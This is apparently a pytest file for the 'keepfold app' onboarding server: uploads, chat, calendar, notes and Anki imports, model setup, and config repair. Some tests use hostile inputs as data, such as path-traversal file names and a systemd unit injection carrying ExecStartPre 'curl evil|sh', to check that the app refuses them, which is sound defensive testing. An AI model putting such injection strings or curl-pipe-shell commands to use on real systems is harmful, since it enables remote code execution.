"""`keepfold app` onboarding: uploads, guided chat and Google activity imports, the one-click
model, and the import cards (notes, calendar, docs, repos, highlights, voice memos, Anki)."""

import io
import json
import os
import shutil
import socket
import sys
import threading
import time
from datetime import UTC, datetime
from pathlib import Path
from urllib.parse import quote

import pytest
from _app_helpers import EXPORTS, FakeProc, _install, call, snapshot, wait_job
from _app_helpers import app as app
from _app_helpers import fakes as fakes
from _app_helpers import vault as vault

from keepfold import ai_apps, clients
from keepfold.app import actions, server, status, wizard

pytestmark = pytest.mark.usefixtures("home")

# ---- onboarding: runner start, one-click model, guided imports -----------------------------


NEW_POSTS = (
    "/api/import/upload",
    "/api/import/preview",
    "/api/import/run",
    "/api/setup/start",
    "/api/setup/model",
    "/api/update/check",
    "/api/update/apply",
)


def upload(
    app,
    data: bytes,
    name: str,
    *,
    length: int | None = None,
    ctype="application/octet-stream",
    token=True,
) -> tuple[int, dict | None]:
    """A raw upload; `length` may claim more than is sent (the body is then not sent)."""
    with socket.create_connection(("127.0.0.1", app.port), timeout=30) as s:
        head = [
            "POST /api/import/upload HTTP/1.1",
            f"Host: 127.0.0.1:{app.port}",
            f"Content-Type: {ctype}",
            f"X-Keepfold-Name: {name}",
            f"Content-Length: {len(data) if length is None else length}",
            "Connection: close",
        ] + ([f"X-Keepfold-Token: {app.token}"] if token else [])
        s.sendall(("\r\n".join(head) + "\r\n\r\n").encode() + (data if length is None else b""))
        raw = b""
        while chunk := s.recv(65536):
            raw += chunk
    head, _, body = raw.partition(b"\r\n\r\n")
    return int(head.split()[1]), json.loads(body) if body else None


def test_new_routes_need_the_key_and_the_origin(app):
    for path in NEW_POSTS:
        assert call(app, "POST", path, {}, token=False)[0] == 401, path
        assert call(app, "POST", path, {}, origin="http://evil.example")[0] == 403, path
        assert call(app, "GET", path)[0] == 405, path
    assert upload(app, b"[]", "a.json", token=False)[0] == 401


def test_upload_is_capped_named_by_the_app_and_typed(app, home):
    code, body = upload(app, b"", "big.zip", length=4 * 2**30 + 1)
    assert code == 413 and "4 GB" in body["error"]
    assert upload(app, b"MZ", "tool.exe")[0] == 400
    assert upload(app, b"[]", "a.json", ctype="application/json")[0] == 415
    data = (EXPORTS / "chatgpt_conversations.json").read_bytes()
    code, body = upload(app, data, "..%5C..%5Cevil%20name.JSON")  # the client's path is ignored
    assert code == 200 and body["size"] == len(data)
    files = list((home / ".keepfold" / "tmp").iterdir())
    assert [p.name for p in files] == [f"upload-{body['upload']}-evilname.json"]
    assert files[0].read_bytes() == data and app.uploads[body["upload"]] == files[0]


def test_upload_keeps_localized_activity_names_and_nothing_hostile(app, home):
    """Takeout's localized My Activity names stay ones activity_file knows; a path, a dot or a
    device name can never reach the file name (the upload-<hex>- prefix comes first)."""
    from keepfold.browse import takeout

    names = {
        "MeineAktivitäten.json": "MeineAktivitäten.json",
        "マイアクティビティ.json": "マイアクティビティ.json",
        "मेरी गतिविधि.json": "मेरीगतिविधि.json",
        "..\\..\\CON.json": "CON.json",
        "a:b.c/../NUL .json": "NUL.json",
    }
    for raw, kept in names.items():
        code, body = upload(app, b"[]", quote(raw))
        assert code == 200, raw
        p = app.uploads[body["upload"]]
        assert p.parent == home / ".keepfold" / "tmp"
        assert p.name == f"upload-{body['upload']}-{kept}", raw
        if "CON" not in raw and "NUL" not in raw:
            assert takeout.activity_file(p.name) == "json", raw


def test_job_times_ignore_a_wall_clock_change(monkeypatch):
    job = server.Job("Import", "import", False)
    job.progress(1, 2, 1, 2, "Reading")
    monkeypatch.setattr(time, "time", lambda: 0.0)  # the clock set back to 1970 mid-job
    v = job.view()
    assert 0 <= v["seconds"] < 5 and v["progress"]["overall"] == 25


def test_port_reuse_only_where_it_skips_time_wait():
    """POSIX reuses an address in TIME_WAIT; Windows' SO_REUSEADDR would share a live port."""
    assert server._Server.allow_reuse_address is (os.name != "nt")


def test_tidy_about_me_starts_no_index_build(app, monkeypatch):
    """Tidy reads me/ pages only, so its Keepfold builds no Index (one each pass otherwise)."""
    from keepfold.mcp_server import Keepfold

    builds = []

    def no_build(self):
        builds.append(1)
        raise AssertionError("tidy needed the index")

    monkeypatch.setattr(Keepfold, "_build_index", lambda self: builds.append(1))
    monkeypatch.setattr(Keepfold, "index", property(no_build))
    assert set(app.tidy_about_me()) >= {"moved", "retired"}
    assert builds == []


def test_guided_chat_import_previews_then_imports(app, home):
    from keepfold import chats

    data = (EXPORTS / "chatgpt_conversations.json").read_bytes()
    _, up = upload(app, data, "conversations.json")
    out = chats.export_root() / "chatgpt"
    assert (
        call(app, "POST", "/api/import/preview", {"source": "chatgpt", "upload": up["upload"]})[0]
        == 200
    )
    job = wait_job(app)
    r = job["result"]
    assert job["error"] is None and r["kind"] == "import-preview" and r["already"] == 0
    assert r["found"] >= 1 and r["lines"][0].startswith("Found ")
    assert not out.exists()  # a dry run: nothing imported
    assert list((home / ".keepfold" / "tmp").iterdir()) == [app.uploads[up["upload"]]]
    call(app, "POST", "/api/import/run", {"source": "chatgpt", "upload": up["upload"]})
    job = wait_job(app)
    assert job["error"] is None and job["result"]["counts"]["conversations"] == r["found"]
    assert len(list(out.glob("*.jsonl"))) == r["found"] and str(out) in job["result"]["lines"][0]
    assert up["upload"] not in app.uploads and not list((home / ".keepfold" / "tmp").iterdir())
    # the path field, and the card's status
    call(
        app,
        "POST",
        "/api/import/preview",
        {"source": "chatgpt", "path": str(EXPORTS / "chatgpt_conversations.json")},
    )
    assert wait_job(app)["result"]["already"] == r["found"]
    _, s, _, _ = call(app, "GET", "/api/setup")
    assert s["imports"]["chatgpt"]["count"] == r["found"] and s["imports"]["claude"]["count"] == 0
    assert set(s["guides"]) >= {"claude", "chatgpt", "gemini", "perplexity", "google-activity"}
    # a failing preview deletes the upload
    _, bad = upload(app, b"not json", "x.json")
    call(app, "POST", "/api/import/preview", {"source": "claude", "upload": bad["upload"]})
    assert wait_job(app)["error"] and bad["upload"] not in app.uploads
    for body in (
        {"source": "myspace", "path": str(EXPORTS)},
        {"source": "chatgpt"},
        {"source": "chatgpt", "path": "relative/x.zip"},
        {"source": "chatgpt", "path": str(home / "missing.zip")},
        {"source": "chatgpt", "upload": "nope"},
    ):
        assert call(app, "POST", "/api/import/preview", body)[0] == 400, body


def test_google_activity_goes_through_the_browse_import(app, home, monkeypatch):
    from keepfold import semantic
    from keepfold.browse import build, sources

    monkeypatch.setattr(sources, "discover", lambda *a, **k: [])
    path = str(EXPORTS / "takeout_MyActivity.json")
    seen: list[bytes] = []
    call(app, "POST", "/api/import/preview", {"source": "google-activity", "path": path})
    job = wait_job(app, seen)
    assert job["result"]["found"] >= 1 and "privacy filter" in job["result"]["note"]
    assert job["result"]["need"] == "embed"  # said at Check already (R3-3)
    _, up = upload(app, Path(path).read_bytes(), "MyActivity.json")
    call(app, "POST", "/api/import/run", {"source": "google-activity", "upload": up["upload"]})
    assert wait_job(app, seen)["result"]["need"] == "embed"  # no search model yet
    assert up["upload"] in app.uploads  # kept, to retry once the model is in
    runs = []

    def fake_run(v, srcs, settings, *, takeout=None, **kw):
        runs.append(takeout)
        return {
            "sources": 0,
            "takeout": len(takeout),
            "private_written": 2,
            "days_from": "2026-09-28",
        }

    monkeypatch.setattr(build, "run", fake_run)
    monkeypatch.setattr(semantic, "load_embedder", lambda *a, **k: lambda texts: None)
    call(app, "POST", "/api/import/run", {"source": "google-activity", "path": path})
    job = wait_job(app, seen)
    assert job["error"] is None and len(runs[0]) >= 1
    assert job["result"]["counts"]["google_rows_used"] == len(runs[0])
    assert "browse" in job["result"]["lines"][0]
    assert b"Dijkstra" not in b"".join(seen)  # counts and dates only


def test_setup_start_and_one_click_model(app, monkeypatch):
    from keepfold import localllm, taint

    started = []
    monkeypatch.setattr(
        wizard,
        "start",
        lambda r: (started.append(r), {"ok": True, "lines": ["running"]})[1],
        raising=False,
    )
    call(app, "POST", "/api/setup/start", {"runner": "ollama"})
    assert wait_job(app)["result"]["ok"] and started == ["ollama"]
    assert call(app, "POST", "/api/setup/start", {"runner": "vllm"})[0] == 400

    class Fake:
        def describe(self):
            return "ollama qwen3.5:2b"

        def classify(self, text, labels):
            return "programming", 0.9

    monkeypatch.setattr(ai_apps, "_which", lambda c: "C:\\o\\ollama.exe" if c == "ollama" else None)
    monkeypatch.setattr(status, "ollama_models", list)
    pulled = []
    monkeypatch.setattr(
        actions, "_popen", lambda args, **k: (pulled.append(args), FakeProc(b"success\n"))[1]
    )
    monkeypatch.setattr(localllm, "find", lambda config=None, **_: Fake())
    call(app, "POST", "/api/setup/model", {"model": "2b", "runner": "ollama"})
    job = wait_job(app)
    assert job["error"] is None and pulled == [["C:\\o\\ollama.exe", "pull", "qwen3.5:2b"]]
    assert job["result"]["answer"] == "programming"  # pull, then Test
    assert taint.config()["localllm"]["model"] == "qwen3.5:2b"


# ---- board2 fixes: the import front door, Ask's missing pieces, cloud form, hardening -----


def _padded(src: Path, dst: Path) -> Path:
    """A copy of a fixture folder whose notes are long enough for the app's import caps (the app
    has no --keep-thin: texts under sources.THIN_CHARS are left out)."""
    shutil.copytree(src, dst)
    for f in dst.rglob("*"):
        if f.suffix in (".md", ".txt"):
            with f.open("a", encoding="utf-8") as h:
                h.write("\n\nPadding so the note is a real one: it says what the page is about.\n")
    return dst


def test_notes_and_calendar_cards_go_through_importers(app, home, vault, tmp_path):
    """R3-1: the notes and calendar cards have guides, preview with the importer's dry run
    (nothing written) and import as `keepfold import` does."""
    from keepfold import importers

    _, s, _, _ = call(app, "GET", "/api/setup")
    for kind in ("notes", "calendar"):
        assert s["guides"][kind]["steps"] == importers.GUIDES[kind]["steps"]
    obsidian = _padded(EXPORTS / "obsidian", tmp_path / "obsidian")
    before = snapshot(vault / "resources")
    call(app, "POST", "/api/import/preview", {"source": "notes", "path": str(EXPORTS / "notion")})
    job = wait_job(app)
    r = job["result"]
    assert job["error"] is None and r["found"] == 2 and "Notion" in r["lines"][0]
    call(
        app,
        "POST",
        "/api/import/preview",
        {"source": "calendar", "path": str(EXPORTS / "calendar.ics")},
    )
    r = wait_job(app)["result"]
    assert r["found"] == 3 and "3 events" in r["lines"][0]
    assert snapshot(vault / "resources") == before  # dry runs
    call(app, "POST", "/api/import/run", {"source": "notes", "path": str(obsidian)})
    job = wait_job(app)
    assert job["error"] is None and job["result"]["counts"] == {"notes": 4}
    assert len(list((vault / "resources").glob("obsidian-*.md"))) == 4
    call(
        app,
        "POST",
        "/api/import/run",
        {"source": "calendar", "path": str(EXPORTS / "calendar.ics")},
    )
    assert wait_job(app)["result"]["counts"] == {"events": 3}
    assert list((vault / "resources").glob("calendar-*.md"))
    _, up = upload(app, (EXPORTS / "calendar.ics").read_bytes(), "my calendar.ics")
    call(app, "POST", "/api/import/preview", {"source": "calendar", "upload": up["upload"]})
    assert wait_job(app)["result"]["found"] == 0  # every event is already in


def test_notes_and_calendar_import_asks_the_tier_and_remembers_it(app, home, vault):
    """C2: the preview names the tier to preselect (last choice, else the default); Import
    sends the page's choice, which is remembered."""
    from keepfold import sources
    from keepfold.vault import Vault

    ics = {"source": "calendar", "path": str(EXPORTS / "calendar.ics")}
    call(app, "POST", "/api/import/preview", ics)
    assert wait_job(app)["result"]["tier"] == "cloud"
    call(app, "POST", "/api/import/run", {**ics, "tier": "skip"})
    r = wait_job(app)["result"]
    assert r["counts"] == {"events": 0} and not list((vault / "resources").glob("calendar-*"))
    call(app, "POST", "/api/import/preview", ics)
    r = wait_job(app)["result"]
    assert r["tier"] == "skip" and r["found"] == 3  # counted as if imported, so Import is on
    call(app, "POST", "/api/import/run", {**ics, "tier": "local"})
    assert wait_job(app)["result"]["counts"] == {"events": 3}
    assert (vault / "resources" / "calendar-private-2026-11.md").is_file()
    assert sources.remembered(Vault(vault)) == {"calendar": sources.Audience.LOCAL}
    # a bad tier is refused before the job, so the upload is kept for a second try
    _, up = upload(app, (EXPORTS / "calendar.ics").read_bytes(), "my calendar.ics")
    run = {"source": "calendar", "upload": up["upload"]}
    for bad in ("public", ["local"], {"a": 1}):
        code, body, _, _ = call(app, "POST", "/api/import/run", {**run, "tier": bad})
        assert code == 400 and "tier must be one of" in body["error"], bad
    call(app, "POST", "/api/import/run", {**run, "tier": "local"})
    assert wait_job(app)["error"] is None


def test_notes_and_calendar_imports_count_and_mark_history(app, home, vault, tmp_path):
    """QA 5 and 8: notes and calendar imports show on their cards like chat imports do (the
    page marks Add your history done from any count); a plain folder is "notes", once."""
    _, s, _, _ = call(app, "GET", "/api/setup")
    assert s["imports"]["notes"] == {"count": 0, "when": None}
    assert s["imports"]["calendar"] == {"count": 0, "when": None}
    plain = tmp_path / "plain"
    plain.mkdir()
    for n in ("one", "two"):
        # the app imports with the L23 caps: a note under 40 characters is left out as thin
        body = f"body {n}: a few real sentences about what I studied today and why it matters."
        (plain / f"{n}.md").write_text(f"# {n}\n\n{body}\n", encoding="utf-8")
    call(app, "POST", "/api/import/preview", {"source": "notes", "path": str(plain)})
    assert wait_job(app)["result"]["lines"][0] == "Found 2 new notes."  # then the importer's tally
    call(app, "POST", "/api/import/run", {"source": "notes", "path": str(plain)})
    assert wait_job(app)["result"]["lines"][0].startswith("Imported 2 notes into ")
    call(
        app,
        "POST",
        "/api/import/run",
        {"source": "calendar", "path": str(EXPORTS / "calendar.ics")},
    )
    wait_job(app)
    _, s, _, _ = call(app, "GET", "/api/setup")
    assert s["imports"]["notes"]["count"] == 2 and s["imports"]["calendar"]["count"] == 3
    assert s["imports"]["notes"]["when"] and s["imports"]["calendar"]["when"]
    assert s["imports"]["chatgpt"]["count"] == 0  # chat cards unchanged


def test_docs_repos_and_highlights_cards(app, home, vault, tmp_path):
    """v9 item 14: the three new cards preview (dry run, tier preselected), import at the
    page's tier, and count on their cards."""
    from test_more_sources import CLIPPINGS, _docs_folder, _pdf, _repo

    _, s, _, _ = call(app, "GET", "/api/setup")
    assert {"docs", "repos", "highlights"} <= set(s["guides"])
    assert s["imports"]["repos"] == {"count": 0, "when": None}
    docs, clip = _docs_folder(tmp_path / "docs"), tmp_path / "My Clippings.txt"
    # the app imports with the L23 caps (no --all): the thesis is made recent and long enough to
    # count (the fixture's 2025 date is older than 12 months), and so is the one-line note
    recent = datetime.now(UTC).strftime("D:%Y%m%d120000Z")
    text = "My thesis is about graph learning and how students keep what they study"
    (docs / "thesis.pdf").write_bytes(_pdf(text, "Graph Thesis", created=recent))
    (docs / "notes.md").write_bytes(b"# Ideas\n\nA note I wrote about how I plan my study weeks.\n")
    clip.write_bytes(CLIPPINGS.encode("utf-8"))
    _repo(tmp_path / "projects", "planner")
    before = snapshot(vault / "resources")
    for source, path, n in (
        ("docs", docs, 3),
        ("repos", tmp_path / "projects", 1),
        ("highlights", clip, 2),
    ):
        call(app, "POST", "/api/import/preview", {"source": source, "path": str(path)})
        r = wait_job(app)["result"]
        assert (
            r["found"] == n
            and r["tier"] == "cloud"
            and r["lines"][0].startswith(f"Found {n} new item")
        ), r
    assert snapshot(vault / "resources") == before
    call(
        app,
        "POST",
        "/api/import/run",
        {"source": "repos", "path": str(tmp_path / "projects"), "tier": "local"},
    )
    assert wait_job(app)["result"]["counts"] == {"repos": 1}
    assert "private: true" in (vault / "resources" / "repo-planner.md").read_text("utf-8")
    call(app, "POST", "/api/import/run", {"source": "highlights", "path": str(clip)})
    assert wait_job(app)["result"]["counts"] == {"highlights": 2}
    call(app, "POST", "/api/import/preview", {"source": "highlights", "path": str(docs)})
    assert "not reading highlights: use the Notes card" in wait_job(app)["error"]
    _, s, _, _ = call(app, "GET", "/api/setup")
    assert s["imports"]["repos"]["count"] == 1 and s["imports"]["highlights"]["count"] == 2


def test_last_indexed_is_one_answer(app, vault):
    """QA 4: Setup's "Index my notes", Status and Dashboard and vault read the same file (the
    vector cache Index my notes writes), so they never disagree."""
    from keepfold import semantic

    def seen():
        _, s, _, _ = call(app, "GET", "/api/setup")
        _, v, _, _ = call(app, "GET", "/api/vault")
        _, st, _, _ = call(app, "GET", "/api/status")
        row = next(r for r in st["rows"] if r["id"] == "vault")
        return s["embed"]["indexed"], v["last_index"], row["detail"]

    (vault / ".keepfold" / "index-snapshot.json").write_text("{}", encoding="utf-8")
    assert seen() == (None, None, "Last indexed not yet.")  # the count is its own label
    (vault / semantic.CACHE).write_bytes(b"x")
    a, b, detail = seen()
    assert a and a == b and detail == f"Last indexed {a}."


def test_doctor_in_the_app_points_at_setup_not_at_keepfold_app(app, vault):
    """QA 8: inside the app, "Run `keepfold app`" is circular; the fix names the Setup step.
    The CLI's own doctor output keeps its wording."""
    from keepfold import doctor

    class Job:
        def say(self, line):
            pass

    lines = actions.doctor(Job(), vault)["lines"]
    assert not any("keepfold app" in x or "Start menu" in x for x in lines), lines
    assert "      fix: in this app, Setup → Search model → Use this model." in lines
    assert "keepfold app" in doctor.check_search_model()[3]


def test_capture_takes_only_its_own_threads_output(capsys):
    """Audit 21 Nov A8: while a job runs, another thread's print (the HTTP server, the update
    check) stays on the console and out of the job's lines."""
    import typer

    said, started, printed = [], threading.Event(), threading.Event()

    class Job:
        def say(self, line):
            said.append(line)

    def other():
        started.wait(5)
        print("from another thread")
        printed.set()

    def fn():
        print("job print")
        started.set()
        printed.wait(5)
        typer.echo("job echo")
        typer.echo("job err", err=True)

    t = threading.Thread(target=other)
    t.start()
    out = actions.capture(Job(), fn)
    t.join()
    assert out == {"ok": True, "lines": ["job print", "job echo", "job err"]}, out
    assert said == out["lines"]
    assert "from another thread" in capsys.readouterr().out


def test_a_route_over_a_closed_stream_flushes_without_raising():
    """`capture` leaves its _Route as sys.stdout; pytest (or a console) later closes the stream
    under it, and the route's own finalizer then flushes it: that must stay silent (CI logs
    showed "ValueError: I/O operation on closed file" at exit)."""

    orig = io.TextIOWrapper(io.BytesIO())  # a real stream, as pytest's capture is
    route = actions._Route(orig)
    orig.close()
    route.flush()
    route.close()  # what the garbage collector runs


def test_llm_settings_refuse_no_model_but_keep_the_switch(app):
    """QA 6: Save with no model is refused (never `model: null`); the on/off switch alone
    still saves; the page gets Ollama's state in Setup's words."""
    from keepfold import taint

    call(app, "POST", "/api/llm/settings", {"model": "qwen3.5:4b", "runner": "ollama"})
    for bad in ({"model": None}, {"model": ""}, {"model": None, "runner": "ollama"}):
        code, body, _, _ = call(app, "POST", "/api/llm/settings", bad)
        assert code == 400 and body["error"] == "Choose a model first.", bad
    assert call(app, "POST", "/api/llm/settings", {"enabled": False})[0] == 200
    assert taint.config()["localllm"] == {
        "model": "qwen3.5:4b",
        "runner": "ollama",
        "enabled": False,
    }


@pytest.mark.parametrize("exe,want", [(None, "not_installed"), ("C:/ollama.exe", "stopped")])
def test_llm_page_says_ollama_state_like_setup(app, monkeypatch, exe, want):
    monkeypatch.setattr(status, "ollama_models", lambda: None)
    monkeypatch.setattr(wizard, "ollama_exe", lambda: exe)
    _, llm, _, _ = call(app, "GET", "/api/llm")
    _, s, _, _ = call(app, "GET", "/api/setup")
    assert llm["ollama_state"] == s["runner"]["ollama"]["state"] == want


def test_claude_code_plugin_route_is_labelled_as_commands(vault, monkeypatch):
    """QA 8: Claude Code's plugin route shows commands, not a config entry."""
    from keepfold import clients

    monkeypatch.setattr(ai_apps.ClaudeCode, "_plugin_route", lambda self: True)
    base = clients.server_entry("keepfold", vault)
    rows = {t["id"]: t for t in ai_apps.describe(base)}
    assert rows["claude-code"]["commands"] is True
    assert rows["claude-code"]["snippet"].startswith("claude plugin ")
    assert not any(t.get("commands") for i, t in rows.items() if i != "claude-code")


@pytest.mark.parametrize(
    "source,name,card",
    [
        ("claude", "notion", "Notes card"),
        ("perplexity", "obsidian", "Notes card"),
        ("chatgpt", "calendar.ics", "Calendar card"),
        ("gemini", "takeout_MyActivity.json", "Google activity card"),
        ("notes", "chatgpt_conversations.json", "ChatGPT"),
    ],
)
def test_a_card_refuses_another_kind_and_names_the_right_card(app, vault, source, name, card):
    """R3-1: a Notion folder in the Claude guide is not imported as Perplexity chats."""
    from keepfold import chats

    call(app, "POST", "/api/import/preview", {"source": source, "path": str(EXPORTS / name)})
    job = wait_job(app)
    assert job["result"] is None and card in job["error"], job
    assert not chats.export_root().exists() or not list(chats.export_root().rglob("*.jsonl"))


def test_uploaded_my_activity_is_still_google_activity(app, vault):
    """An upload keeps a cleaned copy of its name, so `detect` tells MyActivity.json apart
    from a chat export's single .json file, as `keepfold import` does with the real name."""
    data = (EXPORTS / "takeout_MyActivity.json").read_bytes()
    _, up = upload(app, data, "MyActivity.json")
    call(app, "POST", "/api/import/preview", {"source": "google-activity", "upload": up["upload"]})
    job = wait_job(app)
    assert job["error"] is None and job["result"]["found"] >= 1


def test_html_my_activity_uploads_for_google_activity_and_gemini(app, vault):
    """Takeout's HTML is read, so the page takes .html and no hint asks for JSON."""
    from keepfold.browse import takeout

    html = EXPORTS / "takeout_html" / "Takeout" / "My Activity"
    for card, sub in (("google-activity", "Search"), ("gemini", "Gemini Apps")):
        status, up = upload(app, (html / sub / "MyActivity.html").read_bytes(), "MyActivity.html")
        assert status == 200, up
        call(app, "POST", "/api/import/preview", {"source": card, "upload": up["upload"]})
        job = wait_job(app)
        assert job["error"] is None, job
    assert "English" in takeout.READ_HINT and "export again" not in takeout.READ_HINT
    # the file input takes .html: test_web_setup


def test_chat_preview_and_import_copy(app, home):
    """R3-9: no "(those are updated)" after 0, and no /keepfold hint while no app is connected."""
    path = str(EXPORTS / "chatgpt_conversations.json")
    call(app, "POST", "/api/import/preview", {"source": "chatgpt", "path": path})
    line = wait_job(app)["result"]["lines"][0]
    assert "updated" not in line and "0 already" not in line
    call(app, "POST", "/api/import/run", {"source": "chatgpt", "path": path})
    line = wait_job(app)["result"]["lines"][0]
    assert "Connect an AI app" in line and "In Claude, type" not in line
    call(app, "POST", "/api/import/preview", {"source": "chatgpt", "path": path})
    assert "already imported (those are updated)" in wait_job(app)["result"]["lines"][0]


def test_google_activity_preview_says_the_search_model_is_needed(app, monkeypatch):
    """R3-3: the need shows at Check, not after Import, and the result is not ok."""
    from keepfold.browse import sources

    monkeypatch.setattr(sources, "discover", lambda *a, **k: [])
    call(
        app,
        "POST",
        "/api/import/preview",
        {"source": "google-activity", "path": str(EXPORTS / "takeout_MyActivity.json")},
    )
    r = wait_job(app)["result"]
    assert r["need"] == "embed" and r["ok"] is False and r["found"] >= 1
    # the job line never says done for it: test_web_shell


def test_voice_memos_ask_to_install_then_count_without_transcribing(
    app, vault, tmp_path, monkeypatch
):
    """Voice memos: without the speech model, Check asks to install it (nothing downloads);
    with it, Check counts the recordings and only Import transcribes them."""
    from types import SimpleNamespace

    from keepfold import voice_memos

    d = tmp_path / "Recordings"
    d.mkdir()
    (d / "20241103 memo.m4a").write_bytes(b"audio")
    monkeypatch.setattr(voice_memos, "load_transcriber", lambda: None)
    call(app, "POST", "/api/import/preview", {"source": "voice-memos", "path": str(d)})
    r = wait_job(app)["result"]
    assert r["need"] == "voice" and r["ok"] is False and "~150 MB" in r["lines"][0]
    calls = []

    def fake(path, prompt):
        calls.append(path.name)
        return 9, [
            SimpleNamespace(
                start=0, text="A note about the lab report.", no_speech_prob=0.0, avg_logprob=-0.2
            )
        ]

    monkeypatch.setattr(voice_memos, "load_transcriber", lambda: fake)
    call(app, "POST", "/api/import/preview", {"source": "voice-memos", "path": str(d)})
    r = wait_job(app)["result"]
    assert r["found"] == 1 and r["tier"] == "local" and not calls
    call(app, "POST", "/api/import/run", {"source": "voice-memos", "path": str(d)})
    job = wait_job(app)
    assert job["error"] is None and job["result"]["counts"] == {"voice-memos": 1}
    assert calls == ["20241103 memo.m4a"]
    (page,) = (vault / "resources").glob("voice-2024-11-03-*.md")
    assert "private: true" in page.read_text("utf-8")


def test_anki_card_uploads_an_export_previews_and_imports(app, vault, tmp_path):
    """The Anki card takes an uploaded .apkg (and .colpkg), asks the tier, and imports one
    page per deck, linked to its parent deck's, as `keepfold import` does."""
    from test_anki_import import _legacy_apkg

    from keepfold import importers

    _, s, _, _ = call(app, "GET", "/api/setup")
    assert s["guides"]["anki"]["steps"] == importers.GUIDES["anki"]["steps"]
    assert upload(app, b"PK", "decks.colpkg")[0] == 200
    code, up = upload(app, _legacy_apkg(tmp_path).read_bytes(), "Physics.apkg")
    assert code == 200
    call(app, "POST", "/api/import/preview", {"source": "anki", "upload": up["upload"]})
    r = wait_job(app)["result"]
    assert r["found"] == 2 and r["tier"] == "cloud" and not list(vault.glob("resources/deck-*"))
    call(app, "POST", "/api/import/run", {"source": "anki", "upload": up["upload"]})
    job = wait_job(app)
    assert job["error"] is None and job["result"]["counts"] == {"anki": 2}
    page = (vault / "resources" / "deck-anki-physics-optics.md").read_text("utf-8")
    assert "[[deck-anki-physics]]" in page and "## Leeches" in page


@pytest.mark.parametrize("systemd", [True, False])
def test_login_entry_refuses_newlines_and_escapes_dollar(monkeypatch, home, systemd):
    """A vault path cannot add a line to the unit or the .desktop entry; `$` is
    literal in the systemd unit ($$)."""
    import sys
    from pathlib import PurePosixPath

    monkeypatch.setattr(sys, "platform", "linux")
    monkeypatch.setattr(status, "_systemd", lambda: systemd)
    bad = PurePosixPath("/home/u/vault\nExecStartPre=/bin/sh -c 'curl evil|sh'\n#")
    with pytest.raises(ValueError):
        status.login_text(bad)
    assert "ExecStartPre" not in status.login_shown(bad)  # the page shows the refusal
    text = status.login_text(PurePosixPath("/home/u/${HOME} $x"))
    assert ('"/home/u/$${HOME} $$x"' if systemd else '"/home/u/\\\\${HOME} \\\\$x"') in text
    monkeypatch.setattr(sys, "platform", "darwin")
    with pytest.raises(ValueError):
        status.login_text(PurePosixPath("/Users/u/v\x00"))


def test_uploads_are_private_and_old_ones_swept_at_start(app, home):
    """An upload is 0600 (POSIX), and a start removes uploads a killed app left."""
    import os
    import sys

    _, up = upload(app, b"[]", "a.json")
    p = app.uploads[up["upload"]]
    if sys.platform != "win32":
        assert p.stat().st_mode & 0o777 == 0o600
    old = actions.tmp_dir() / "upload-0123456789abcdef.zip"
    old.write_bytes(b"x")
    os.utime(old, (time.time() - 2 * 86400,) * 2)
    srv, _ = server.make_server(None)
    srv.server_close()
    assert not old.exists() and p.exists()


def test_a_vault_error_in_a_job_shows_its_message(app):
    """r4 F4: VaultError text is written for users; other errors stay type-only."""
    from keepfold.vault import VaultError

    def boom(job):
        raise VaultError("invalid_argument", "Found no .ics calendar in x.zip.")

    app.jobs.start("Boom", "setup", boom, quiet_errors=True)
    assert wait_job(app)["error"] == "Found no .ics calendar in x.zip."


def test_status_has_an_ai_apps_row(app):
    """R3-10: Status says whether any AI app is connected."""
    _, js, _, _ = call(app, "GET", "/api/status")
    r = next(r for r in js["rows"] if r["id"] == "apps")
    assert r["state"] == "off" and r["action"]["go"] == "connect"


def test_status_says_when_a_mac_has_keepfolds_notifications_off(vault):
    """Owner, 28 Nov: a row on Status only while macOS has Keepfold's notifications turned off."""
    from keepfold.app import desktop

    assert "notify" not in [r["id"] for r in status.rows(vault)]
    desktop.save_state("notify_denied", True)
    row = next(r for r in status.rows(vault) if r["id"] == "notify")
    assert (row["state"], row["value"]) == ("warn", "off in System Settings")
    desktop.save_state("notify_denied", False)
    assert "notify" not in [r["id"] for r in status.rows(vault)]


@pytest.mark.skipif(
    sys.platform != "win32",
    reason="KeepfoldSetup.exe and the Store Claude Desktop's Claude-Data folder",
)
def test_connect_points_claude_desktop_at_the_installed_keepfold_and_repairs_a_stale_copy(
    app, home, vault
):
    """One Keepfold version. A `uv tool` copy in the Claude Desktop config is reported on
    Status and Apply under Connect rewrites only its entry (backup first, other keys kept)."""
    exe = _install(home)
    cfg = home / "LOCALAPPDATA" / "Claude-Data" / "claude_p1" / "claude_desktop_config.json"
    cfg.parent.mkdir(parents=True)
    tool = str(home / ".local" / "bin" / "keepfold.exe")
    old = {
        "theme": "dark",
        "mcpServers": {
            "other": {"command": "x", "args": ["y"]},
            "keepfold": {"command": tool, "args": ["mcp", "--vault", str(vault)]},
        },
    }
    cfg.write_text(json.dumps(old), encoding="utf-8")

    row = next(r for r in status.rows(vault) if r["id"] == "apps")
    assert row["state"] == "warn" and "different copy of Keepfold" in row["value"]
    assert str(cfg) in row["detail"] and row["action"] == {"go": "connect", "label": "Fix"}

    want = {"claude-desktop": True}
    _, plan, _, _ = call(app, "POST", "/api/connect/plan", {"want": want})
    assert [(r["id"], r["change"]) for r in plan["rows"]] == [("claude-desktop", "update")]
    assert call(app, "POST", "/api/connect/apply", {"want": want})[0] == 200
    assert wait_job(app)["error"] is None
    got = json.loads(cfg.read_text(encoding="utf-8"))
    assert got["theme"] == "dark" and got["mcpServers"]["other"] == old["mcpServers"]["other"]
    assert got["mcpServers"]["keepfold"] == {
        "command": str(exe),
        "args": ["mcp", "--vault", str(vault.resolve())],
    }
    assert [
        json.loads(b.read_text(encoding="utf-8"))
        for b in cfg.parent.glob(cfg.name + ".keepfold-*.bak")
    ] == [old]
    assert not list(cfg.parent.glob("*.tmp"))
    assert next(r for r in status.rows(vault) if r["id"] == "apps")["state"] != "warn"


def test_without_an_install_connect_keeps_the_keepfold_on_path(app, home, vault, monkeypatch):
    monkeypatch.setattr("keepfold.clients.keepfold_command", lambda: "/abs/keepfold")
    assert clients.installed_keepfold() is None
    assert app.entry()["command"] == "/abs/keepfold"
    assert not clients.other_copy({"command": "/elsewhere/keepfold"})  # nothing to repair
    d = home / "LOCALAPPDATA" / "Programs" / "Keepfold"  # a folder without the marker: no install
    (d / "bin").mkdir(parents=True)
    (d / "bin" / "keepfold.exe").write_bytes(b"")
    assert clients.installed_keepfold() is None
    (d / "keepfold-install.txt").write_text("x", encoding="utf-8")
    assert app.entry()["command"] == str(d / "bin" / "keepfold.exe")
    assert not clients.other_copy({"command": str(d / "bin" / "keepfold.exe")})
    assert clients.other_copy({"command": "/elsewhere/keepfold"})


